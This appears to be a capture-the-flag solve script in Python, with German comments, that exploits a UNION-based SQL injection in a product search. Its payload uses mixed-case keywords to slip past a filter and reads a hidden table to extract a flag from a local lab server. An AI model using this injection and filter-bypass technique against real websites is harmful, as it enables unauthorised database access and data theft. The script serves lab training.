#!/usr/bin/env python3
"""c05: UNION-basierte SQLi in der Produktsuche. Naiver Filter blockt nur klein
geschriebene Keywords -> mit gemischter Schreibweise (UnIoN SeLeCT) umgehen.
Die versteckte Tabelle ks_internal findet man vorher über sqlite_master."""
import re, sys, requests
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"

# Spalten passend zu products: id, name, price, description -> note in Spalte 2 (name)
payload = "zzz%' UnIoN SeLeCt 1, note, 1, 1 FROM ks_internal-- -"
r = requests.get(f"{BASE}/search", params={"q": payload})
print(re.search(r"KS\{[0-9a-f-]{36}\}", r.text).group(0))
